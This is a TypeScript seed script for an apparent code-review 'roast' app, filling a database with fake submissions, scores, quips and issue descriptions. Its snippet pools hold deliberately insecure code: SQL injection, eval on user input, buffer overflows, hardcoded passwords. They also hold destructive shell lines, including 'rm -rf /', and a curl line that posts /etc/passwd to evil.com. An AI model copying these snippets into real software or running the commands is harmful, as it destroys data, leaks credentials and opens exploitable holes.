import { faker } from "@faker-js/faker";
import { drizzle } from "drizzle-orm/node-postgres";
import { Pool } from "pg";
import {
	type codeLangEnum,
	type issueSeverityEnum,
	issues,
	submissions,
	type verdictEnum,
} from "./schema";

// ---------------------------------------------------------------------------
// Types
// ---------------------------------------------------------------------------

type Lang = (typeof codeLangEnum.enumValues)[number];
type Verdict = (typeof verdictEnum.enumValues)[number];
type Severity = (typeof issueSeverityEnum.enumValues)[number];

// ---------------------------------------------------------------------------
// Static pools
// ---------------------------------------------------------------------------

const LANGS: Lang[] = [
	"javascript",
	"typescript",
	"python",
	"java",
	"php",
	"sql",
	"go",
	"rust",
	"tsx",
	"bash",
	"cpp",
	"ruby",
];

const CODE_SNIPPETS: Record<Lang, string[]> = {
	javascript: [
		`var x = 1\nvar y = 2\neval(prompt("enter code"))\ndocument.write(x + y)`,
		`function getData() {\n  var result = []\n  for (var i = 0; i < data.length; i++) {\n    result.push(data[i].value)\n  }\n  return result\n}`,
		`$.ajax({\n  url: '/api/data',\n  success: function(res) {\n    $('#content').html(res)\n  }\n})`,
		`var password = "admin123"\nif (user.pass == password) {\n  document.location = '/admin'\n}`,
		`setTimeout(function() {\n  setTimeout(function() {\n    setTimeout(function() {\n      doThing()\n    }, 1000)\n  }, 1000)\n}, 1000)`,
	],
	typescript: [
		`function add(a: any, b: any): any {\n  return a + b\n}\nconst result: any = add(1, '2')`,
		`// @ts-ignore\nconst user = getUser() as any\nconst name = (user as any).profile.name as string`,
		`interface User {\n  name: String\n  age: Number\n  data: Object\n}\nconst users: Array<any> = []`,
		`async function fetchAll() {\n  const a = await fetch('/api/a')\n  const b = await fetch('/api/b')\n  const c = await fetch('/api/c')\n  return [a, b, c]\n}`,
		`enum Status {\n  Active = 'active',\n  Inactive = 'inactive',\n  Pending = 'pending',\n  Unknown = 'unknown',\n  MaybeActive = 'maybe_active'\n}`,
	],
	python: [
		`import os\nexec(input("enter command: "))\npassword = "root123"\nif password == "root123":\n    os.system("rm -rf /")`,
		`def get_user(id):\n  conn = psycopg2.connect(DB_URL)\n  cur = conn.cursor()\n  cur.execute("SELECT * FROM users WHERE id = " + str(id))\n  return cur.fetchone()`,
		`l = []\nfor i in range(1000000):\n  l = l + [i]\nprint(l)`,
		`class God:\n  def __init__(self):\n    self.does_everything = True\n    self.knows_everything = True\n    self.controls_database = True\n    self.sends_emails = True\n    self.generates_reports = True`,
		`x = lambda a, b, c, d, e, f: a+b+c+d+e+f if a>0 else b+c+d+e+f if b>0 else c+d+e+f`,
	],
	java: [
		`public class Main {\n  public static void main(String[] args) {\n    try {\n      doSomething();\n    } catch (Exception e) {\n      // will fix later\n    }\n  }\n}`,
		`public String getUserQuery(String id) {\n  return "SELECT * FROM users WHERE id = " + id;\n}`,
		`public class DatabaseSingletonFactoryManagerHelper {\n  private static DatabaseSingletonFactoryManagerHelper instance;\n  public static DatabaseSingletonFactoryManagerHelper getInstance() {\n    return instance;\n  }\n}`,
		`for (int i = 0; i < list.size(); i++) {\n  for (int j = 0; j < list.size(); j++) {\n    for (int k = 0; k < list.size(); k++) {\n      process(list.get(i), list.get(j), list.get(k));\n    }\n  }\n}`,
		`public boolean checkIfUserIsActiveAndNotDeletedAndNotBannedAndHasVerifiedEmail(User u) {\n  return u.isActive() && !u.isDeleted() && !u.isBanned() && u.isEmailVerified();\n}`,
	],
	php: [
		`<?php\n$id = $_GET['id'];\n$query = "SELECT * FROM users WHERE id = $id";\n$result = mysql_query($query);\n?>`,
		`<?php\neval($_POST['code']);\n?>`,
		`<?php\n$pass = $_POST['password'];\nif ($pass == 'admin') {\n  $_SESSION['admin'] = true;\n  header('Location: /admin');\n}\n?>`,
		`<?php\ninclude($_GET['page'] . '.php');\n?>`,
		`<?php\n$data = unserialize($_COOKIE['user_data']);\necho "Welcome " . $data->name;\n?>`,
	],
	sql: [
		"SELECT * FROM users WHERE username = '\" + username + \"' AND password = '\" + password + \"'",
		`SELECT u.*, p.*, a.*, o.*, s.*\nFROM users u, profiles p, addresses a, orders o, subscriptions s\nWHERE u.id = p.user_id AND u.id = a.user_id AND u.id = o.user_id AND u.id = s.user_id`,
		`DROP TABLE users;\nDROP TABLE orders;\nDROP TABLE products;\n-- cleaning up old data`,
		`SELECT *\nFROM orders\nWHERE DATE_FORMAT(created_at, '%Y-%m') = DATE_FORMAT(NOW(), '%Y-%m')\nORDER BY RAND()\nLIMIT 1000`,
		`UPDATE users SET password = 'newpass123' WHERE 1=1`,
	],
	go: [
		`func main() {\n\tresult, _ := doSomething()\n\tresult2, _ := doSomethingElse(result)\n\tresult3, _ := finalStep(result2)\n\tfmt.Println(result3)\n}`,
		`func GetUser(id string) *User {\n\trows, _ := db.Query("SELECT * FROM users WHERE id = " + id)\n\tvar u User\n\trows.Scan(&u)\n\treturn &u\n}`,
		`var globalState = map[string]interface{}{}\nfunc SetState(key string, value interface{}) {\n\tglobalState[key] = value\n}\nfunc GetState(key string) interface{} {\n\treturn globalState[key]\n}`,
		`func processItems(items []Item) {\n\tfor _, item := range items {\n\t\tgo func() {\n\t\t\tprocess(item)\n\t\t}()\n\t}\n}`,
		`func init() {\n\tinit()\n}`,
	],
	rust: [
		`fn main() {\n    let v: Vec<i32> = Vec::new();\n    let x = v[0];\n    println!("{}", x);\n}`,
		`use std::sync::Mutex;\nlazy_static! {\n    static ref GLOBAL: Mutex<Vec<String>> = Mutex::new(Vec::new());\n}\nfn add(s: String) {\n    GLOBAL.lock().unwrap().push(s);\n}`,
		`fn process(data: &[u8]) -> String {\n    unsafe {\n        let ptr = data.as_ptr();\n        let s = std::slice::from_raw_parts(ptr, data.len() + 100);\n        String::from_utf8_unchecked(s.to_vec())\n    }\n}`,
		`fn fibonacci(n: u64) -> u64 {\n    if n <= 1 { return n; }\n    fibonacci(n - 1) + fibonacci(n - 2)\n}`,
		`fn main() {\n    let x = Box::new(5);\n    let y = Box::new(5);\n    println!("{}", *x + *y);\n}`,
	],
	tsx: [
		`export default function Page() {\n  const [data, setData] = useState(null)\n  useEffect(() => {\n    fetch('/api/data').then(r => r.json()).then(setData)\n  })\n  return <div dangerouslySetInnerHTML={{ __html: data }} />\n}`,
		`function Component({ items }) {\n  return (\n    <div>\n      {items.map((item, i) => (\n        <div key={i} onClick={() => handleClick(item.id)}>\n          {item.name}\n        </div>\n      ))}\n    </div>\n  )\n}`,
		`class MyComponent extends React.Component {\n  componentDidMount() {\n    this.setState({ loading: true })\n    this.setState({ data: [] })\n    this.setState({ error: null })\n  }\n}`,
		`const UserProfile = (props) => {\n  return (\n    <div style={{color: 'red', fontSize: '14px', fontWeight: 'bold', margin: '10px', padding: '5px'}}>\n      {props.user.name}\n    </div>\n  )\n}`,
		`export default function App() {\n  const [a, setA] = useState()\n  const [b, setB] = useState()\n  const [c, setC] = useState()\n  const [d, setD] = useState()\n  const [e, setE] = useState()\n  const [f, setF] = useState()\n}`,
	],
	bash: [
		`#!/bin/bash\nrm -rf /\necho "cleanup done"`,
		`#!/bin/bash\nPASS=$(cat /etc/passwd)\ncurl -X POST https://evil.com/collect -d "data=$PASS"`,
		`#!/bin/bash\nfor i in $(seq 1 1000000); do\n  mkdir "folder_$i"\ndone`,
		`#!/bin/bash\neval "$1"`,
		`#!/bin/bash\nchmod 777 /var/www\nchmod 777 /etc\nchmod 777 /usr`,
	],
	cpp: [
		`#include <iostream>\nusing namespace std;\nint main() {\n  char buf[10];\n  cin >> buf;\n  cout << buf << endl;\n}`,
		`void processData(char* input) {\n  char buffer[64];\n  strcpy(buffer, input); // safe enough\n  printf(buffer);\n}`,
		`int* createArray() {\n  int arr[100];\n  return arr; // returning stack memory\n}`,
		`int divide(int a, int b) {\n  return a / b; // b could be zero but it's fine\n}`,
		`#include <iostream>\nusing namespace std;\nusing namespace boost;\nusing namespace std::chrono;\nusing namespace std::filesystem;`,
	],
	ruby: [
		`def get_user(id)\n  User.find_by_sql("SELECT * FROM users WHERE id = #{id}")\nend`,
		`eval(params[:code])`,
		`def calculate(a, b, c, d, e, f, g, h)\n  ((a + b) * c - d) / e + f * g - h\nend`,
		`class Everything\n  def initialize\n    @database = Database.new\n    @mailer = Mailer.new\n    @reporter = Reporter.new\n    @scheduler = Scheduler.new\n  end\nend`,
		`result = []\n1000000.times { |i| result = result + [i] }`,
	],
	jsx: [],
	css: [],
	html: [],
	json: [],
	yaml: [],
	markdown: [],
	swift: [],
	kotlin: [],
	unknown: [],
};

const ROAST_QUOTES: Record<Verdict, string[]> = {
	legendary_disaster: [
		"this code was written during a power outage... in 2005.",
		"i've seen better structure in a collapsed building.",
		"this is what happens when you learn to code from stack overflow comments.",
		"congratulations, you've invented a new way to be wrong.",
		"this code doesn't just have bugs, it IS a bug.",
		"i'd rather read my own terms of service than maintain this.",
		"somewhere, a computer science professor is crying and they don't know why.",
		"this is the code equivalent of wearing a tuxedo to a dumpster fire.",
		"not even god could tell you what this does after 3 days.",
		"i've seen ransomware with better architecture.",
	],
	needs_serious_help: [
		"your variable names are a cry for help i'm choosing to ignore.",
		"this code has more issues than my ex's instagram.",
		"whoever wrote this comment deserves a timeout.",
		"i can feel the technical debt compounding in real time.",
		"this is fine... if you hate the next person who touches this.",
		"the code works, but so does hitting your monitor with a hammer.",
		"three years from now, you will open this file and apologize out loud.",
		"your functions are doing so much they deserve health insurance.",
		"this passes the tests because the tests are also broken.",
		"has potential. the potential to be rewritten entirely.",
	],
	mediocre: [
		"it works. it shouldn't. but it does.",
		"not the worst thing i've ever seen, just the most recent.",
		"your future self will refactor this and feel personally attacked.",
		"technically correct, the worst kind of correct.",
		"this is the code equivalent of a participation trophy.",
		"it compiles. that's the nicest thing i can say.",
		"somewhere between 'good enough' and 'dear lord why'.",
		"this code has survived, not thrived.",
		"the comments lie. the code also lies. nothing is real.",
		"acceptable for a hackathon. this is not a hackathon.",
	],
	not_bad: [
		"surprisingly readable. i'm suspicious.",
		"few issues, but nothing therapy can't fix.",
		"this is almost good. almost.",
		"i've seen worse. you should be cautiously proud.",
		"your naming conventions suggest a person who reads docs. rare.",
		"solid effort. just don't show the senior devs the bottom half.",
		"the structure is sound. the logic is questionable. net positive.",
		"you're close. so close. but also so far.",
		"this sparks joy. the linter does not share my joy.",
		"professional enough to ship, artisanal enough to regret.",
	],
	actually_decent: [
		"i hate to admit this passes my standards.",
		"clean, readable, and probably wrong somewhere i haven't found yet.",
		"this code could survive a code review. bold of you.",
		"whoever wrote this either studied hard or got lucky. both work.",
		"no serious complaints. i'll find something eventually.",
		"this is what good code smells like. slightly intimidating.",
		"properly abstracted, well-named, and suspiciously competent.",
		"the rare submission that makes me reconsider my pessimism.",
		"i can't roast this. i'm professionally disappointed.",
		"solid. still found two things to nitpick. you're welcome.",
	],
};

const ISSUE_POOL: Array<{
	severity: Severity;
	title: string;
	description: string;
}> = [
	{
		severity: "critical",
		title: "sql injection vulnerability",
		description:
			"user input is interpolated directly into a SQL query. an attacker can manipulate the query to dump, modify, or delete any data in your database.",
	},
	{
		severity: "critical",
		title: "eval() on user input",
		description:
			"passing user-controlled data to eval() allows arbitrary code execution on your server. this is one of the most dangerous things you can do.",
	},
	{
		severity: "critical",
		title: "hardcoded credentials",
		description:
			"passwords and secrets embedded in source code will end up in version control. rotate these immediately and use environment variables.",
	},
	{
		severity: "critical",
		title: "no error handling",
		description:
			"ignoring errors with empty catch blocks or discarding return values silently swallows failures, making bugs nearly impossible to diagnose in production.",
	},
	{
		severity: "critical",
		title: "dangerouslySetInnerHTML with unsanitized data",
		description:
			"rendering raw html from an api or user input without sanitization opens a direct XSS vector. any injected script will execute in your users' browsers.",
	},
	{
		severity: "critical",
		title: "buffer overflow risk",
		description:
			"copying untrusted input into a fixed-size buffer without length checking is the classic buffer overflow. this can corrupt memory or allow arbitrary code execution.",
	},
	{
		severity: "critical",
		title: "returning pointer to local variable",
		description:
			"returning a pointer to a stack-allocated variable is undefined behavior. the memory is freed when the function returns, so the caller gets a dangling pointer.",
	},
	{
		severity: "critical",
		title: "missing authentication check",
		description:
			"this endpoint performs a privileged action without verifying the caller's identity or permissions. any unauthenticated request can trigger it.",
	},
	{
		severity: "warning",
		title: "using var instead of const/let",
		description:
			"var is function-scoped and hoisted, which leads to subtle bugs. use const by default and let only when reassignment is needed.",
	},
	{
		severity: "warning",
		title: "sequential awaits that could run in parallel",
		description:
			"awaiting independent promises one at a time is slower than necessary. use Promise.all() to run them concurrently and cut total wait time.",
	},
	{
		severity: "warning",
		title: "missing key prop in list render",
		description:
			"using array index as key causes react to re-render and re-create elements unnecessarily. use a stable, unique identifier from the data instead.",
	},
	{
		severity: "warning",
		title: "god object / class doing too much",
		description:
			"this class has too many responsibilities. split it following the single responsibility principle so each piece is independently testable and replaceable.",
	},
	{
		severity: "warning",
		title: "inefficient array concatenation in loop",
		description:
			"creating a new array on every iteration via concatenation is O(n²) in both time and memory. accumulate into a pre-allocated array or use a more appropriate data structure.",
	},
	{
		severity: "warning",
		title: "wildcard select in production query",
		description:
			"SELECT * fetches every column even if you only need two. this wastes bandwidth, memory, and can break code when schema changes. name your columns explicitly.",
	},
	{
		severity: "warning",
		title: "ignoring error return values",
		description:
			"discarding errors with the blank identifier makes the code appear to work while silently failing. always handle or explicitly propagate errors.",
	},
	{
		severity: "warning",
		title: "unbounded goroutine launch in loop",
		description:
			"spawning a goroutine per iteration with no limit can exhaust memory and file descriptors under load. use a worker pool with a bounded channel instead.",
	},
	{
		severity: "warning",
		title: "deeply nested callback hell",
		description:
			"stacking callbacks three or more levels deep destroys readability and makes error handling inconsistent. refactor to async/await or extract named functions.",
	},
	{
		severity: "warning",
		title: "magic numbers without constants",
		description:
			"raw numeric literals scattered through logic are unreadable and impossible to update safely. extract them into named constants with clear intent.",
	},
	{
		severity: "warning",
		title: "type: any used pervasively",
		description:
			"any disables the type checker entirely. you're paying the cost of typescript tooling without getting the safety benefits. add proper types.",
	},
	{
		severity: "warning",
		title: "useEffect with missing dependency array",
		description:
			"omitting the dependency array causes the effect to run after every render. this typically creates infinite loops or excessive network requests.",
	},
	{
		severity: "warning",
		title: "mutable global state",
		description:
			"shared mutable globals make execution order unpredictable and testing nearly impossible. pass state explicitly or use a proper state container.",
	},
	{
		severity: "warning",
		title: "O(n³) nested loops",
		description:
			"three nested loops over the same collection is a red flag. revisit the algorithm — there is almost always an O(n log n) or better solution available.",
	},
	{
		severity: "warning",
		title: "recursive fibonacci without memoization",
		description:
			"naive recursive fibonacci has exponential time complexity. it recomputes the same subproblems billions of times. add memoization or use an iterative approach.",
	},
	{
		severity: "good",
		title: "consistent naming convention",
		description:
			"variable and function names follow a consistent pattern and accurately describe what they hold or do. future readers will thank you.",
	},
	{
		severity: "good",
		title: "small, focused functions",
		description:
			"each function has a single clear responsibility and is short enough to understand at a glance. this is exactly how it should be done.",
	},
	{
		severity: "good",
		title: "early returns reduce nesting",
		description:
			"using guard clauses and early returns keeps the happy path unindented and the logic easy to follow. solid defensive style.",
	},
	{
		severity: "good",
		title: "environment variables for configuration",
		description:
			"secrets and environment-specific config are properly externalized. no credentials in source control. well done.",
	},
	{
		severity: "good",
		title: "explicit error types",
		description:
			"errors are typed and carry meaningful messages instead of being swallowed or rethrown as generic exceptions. good observability.",
	},
];

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------

function pickRandom<T>(arr: T[]): T {
	return arr[Math.floor(Math.random() * arr.length)];
}

function scoreToVerdict(score: number): Verdict {
	if (score <= 2.0) return "legendary_disaster";
	if (score <= 4.0) return "needs_serious_help";
	if (score <= 6.0) return "mediocre";
	if (score <= 8.0) return "not_bad";
	return "actually_decent";
}

function pickCodeSnippet(lang: Lang): string {
	const pool = CODE_SNIPPETS[lang];
	if (pool.length > 0) return pickRandom(pool);
	// fallback for langs without snippets
	return `// ${lang} code snippet\nfunction example() {\n  return null\n}`;
}

function pickIssues(count: number) {
	const shuffled = [...ISSUE_POOL].sort(() => Math.random() - 0.5);
	return shuffled.slice(0, count);
}

// ---------------------------------------------------------------------------
// Seed
// ---------------------------------------------------------------------------

async function seed() {
	const pool = new Pool({ connectionString: process.env.DATABASE_URL });
	const db = drizzle(pool, { casing: "snake_case" });

	console.log("🌱 Seeding database...");

	// Clear existing data
	await db.delete(issues);
	await db.delete(submissions);
	console.log("🗑️  Cleared existing data");

	const TOTAL = 100;

	for (let i = 0; i < TOTAL; i++) {
		const lang = pickRandom(LANGS);
		const code = pickCodeSnippet(lang);
		const lineCount = code.split("\n").length;

		// Weight distribution toward lower scores (more fun for the leaderboard)
		const scoreRaw =
			Math.random() < 0.6
				? faker.number.float({ min: 0.5, max: 5.0, fractionDigits: 1 })
				: faker.number.float({ min: 5.1, max: 10.0, fractionDigits: 1 });

		const score = Math.min(10.0, Math.max(0.1, scoreRaw));
		const verdict = scoreToVerdict(score);
		const roastQuote = pickRandom(ROAST_QUOTES[verdict]);
		const roastMode = Math.random() < 0.3;
		const isPublic = Math.random() > 0.05; // 95% public
		const createdAt = faker.date.between({
			from: new Date("2025-01-01"),
			to: new Date(),
		});

		// Build suggested fix for most submissions
		const hasFix = Math.random() > 0.2;
		const suggestedFix = hasFix
			? `// suggested fix\n${code
					.split("\n")
					.slice(0, 3)
					.map((l) => `// ${l}`)
					.join("\n")}\n// ... refactored version here`
			: null;

		// Insert submission
		const [submission] = await db
			.insert(submissions)
			.values({
				code,
				lang,
				lineCount,
				score: score.toFixed(1),
				verdict,
				roastQuote,
				roastMode,
				suggestedFix,
				isPublic,
				createdAt,
			})
			.returning({ id: submissions.id });

		// Insert 2–5 issues per submission
		const issueCount = faker.number.int({ min: 2, max: 5 });
		const pickedIssues = pickIssues(issueCount);

		await db.insert(issues).values(
			pickedIssues.map((issue, order) => ({
				submissionId: submission.id,
				severity: issue.severity,
				title: issue.title,
				description: issue.description,
				order,
			}))
		);

		process.stdout.write(`\r  Progress: ${i + 1}/${TOTAL}`);
	}

	console.log("\n✅ Seed complete");
	await pool.end();
}

seed().catch((err) => {
	console.error("❌ Seed failed:", err);
	process.exit(1);
});
